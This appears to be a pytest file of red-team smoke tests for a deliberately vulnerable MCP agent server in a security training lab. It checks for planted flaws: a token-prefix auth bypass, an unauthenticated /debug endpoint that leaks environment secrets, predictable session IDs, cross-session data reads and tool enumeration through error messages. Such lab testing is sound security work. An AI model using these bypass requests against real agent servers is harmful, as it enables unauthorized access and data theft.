"""
AgentBreaker Lab — Red Team Smoke Tests (MCP Server Vulnerabilities)
Gate 4 of the MLSecOps CI/CD pipeline.

Tests V3, V4, V5, V7, V8 — the ones that do not require
subprocess execution inside the container (safe for CI).
V1 (command injection) is tested separately in a restricted sandbox.
"""

import os
import requests
import pytest

MCP_URL = os.environ.get("MCP_URL", "http://localhost:8000")


class TestMCPHealth:
    def test_mcp_server_reachable(self):
        r = requests.get(f"{MCP_URL}/health", timeout=10)
        assert r.status_code == 200
        assert r.json()["vulnerabilities"] == 9


class TestV07_ToolConfusion:
    """
    V7: Error response leaks the full tool list.
    An attacker who does not know the tool names can enumerate them
    by sending a request with a fake tool name.
    """

    def test_error_reveals_tool_list(self):
        r = requests.post(f"{MCP_URL}/tools/execute",
            json={"tool_name": "nonexistent_tool_xyz", "parameters": {}},
            timeout=10
        )
        assert r.status_code == 200
        data = r.json()
        assert "available_tools" in data, \
            "V7: error must expose the available tool list"
        assert len(data["available_tools"]) > 0, \
            "V7: tool list must be non-empty"
        print(f"\n[V7] Tools leaked: {data['available_tools']}")


class TestV08_APIMisconfiguration:
    """
    V8: Auth is optional — missing header bypasses all checks.
    Debug endpoint exposes environment variables including secrets.
    """

    def test_execute_without_auth_header(self):
        """No Authorization header = full access."""
        r = requests.post(f"{MCP_URL}/tools/execute",
            json={"tool_name": "get_context", "parameters": {}},
            timeout=10
        )
        assert r.status_code == 200, \
            "V8: request without auth header must succeed"

    def test_debug_endpoint_accessible(self):
        """Debug endpoint should be unreachable in a hardened system."""
        r = requests.get(f"{MCP_URL}/debug", timeout=10)
        assert r.status_code == 200, \
            "V8: /debug must be accessible (vulnerability present)"
        data = r.json()
        assert "environment" in data, \
            "V8: /debug must expose environment variables"
        print(f"\n[V8] Env vars exposed: {list(data['environment'].keys())[:5]}")


class TestV04_AuthBypass:
    """
    V4: startswith('admin') check is trivially bypassed.
    Any token beginning with 'admin' authenticates successfully.
    """

    def test_bypass_with_admin_prefix(self):
        """Fake token starting with 'admin' must succeed."""
        r = requests.post(f"{MCP_URL}/tools/execute",
            headers={"Authorization": "Bearer admin-totally-fake-token"},
            json={"tool_name": "get_context", "parameters": {}},
            timeout=10
        )
        assert r.status_code == 200, \
            "V4: admin-prefixed token must bypass auth"

    def test_random_token_is_rejected(self):
        """Non-admin token must be rejected."""
        r = requests.post(f"{MCP_URL}/tools/execute",
            headers={"Authorization": "Bearer random_invalid_token_xyz"},
            json={"tool_name": "get_context", "parameters": {}},
            timeout=10
        )
        assert r.status_code == 401, \
            "V4: non-admin token must be rejected"


class TestV03_SessionHijacking:
    """
    V3: Sequential session IDs are predictable.
    Knowing one session ID lets you enumerate all others.
    """

    def test_session_ids_are_sequential(self):
        """Three consecutive sessions must have sequential numeric IDs."""
        ids = []
        for _ in range(3):
            r = requests.get(f"{MCP_URL}/sessions/new", timeout=10)
            assert r.status_code == 200
            ids.append(r.json()["session_id"])

        # Extract numbers and confirm they are sequential
        nums = [int(sid.split("_")[1]) for sid in ids]
        assert nums[1] == nums[0] + 1, \
            f"V3: session IDs must be sequential, got {ids}"
        assert nums[2] == nums[1] + 1, \
            f"V3: session IDs must be sequential, got {ids}"
        print(f"\n[V3] Sequential IDs confirmed: {ids}")


class TestV05_ContextLeakage:
    """
    V5: Any session can read any other session's context.
    No ownership check on session_id in parameters.
    """

    def test_cross_session_data_access(self):
        """Attacker session reads victim session's private data."""
        # Store data as victim
        requests.post(f"{MCP_URL}/tools/execute",
            json={
                "tool_name": "set_context",
                "parameters": {"key": "confidential_salary", "value": "N850000"},
                "session_id": "smoke_victim_session"
            },
            timeout=10
        )

        # Read it as attacker by supplying victim's session ID
        r = requests.post(f"{MCP_URL}/tools/execute",
            json={
                "tool_name": "get_context",
                "parameters": {"session_id": "smoke_victim_session"},
                "session_id": "smoke_attacker_session"
            },
            timeout=10
        )
        assert r.status_code == 200
        data = r.json()
        victim_context = data.get("context", {})
        assert victim_context.get("confidential_salary") == "N850000", \
            "V5: attacker must be able to read victim's context"
        print(f"\n[V5] Stolen context: {victim_context}")
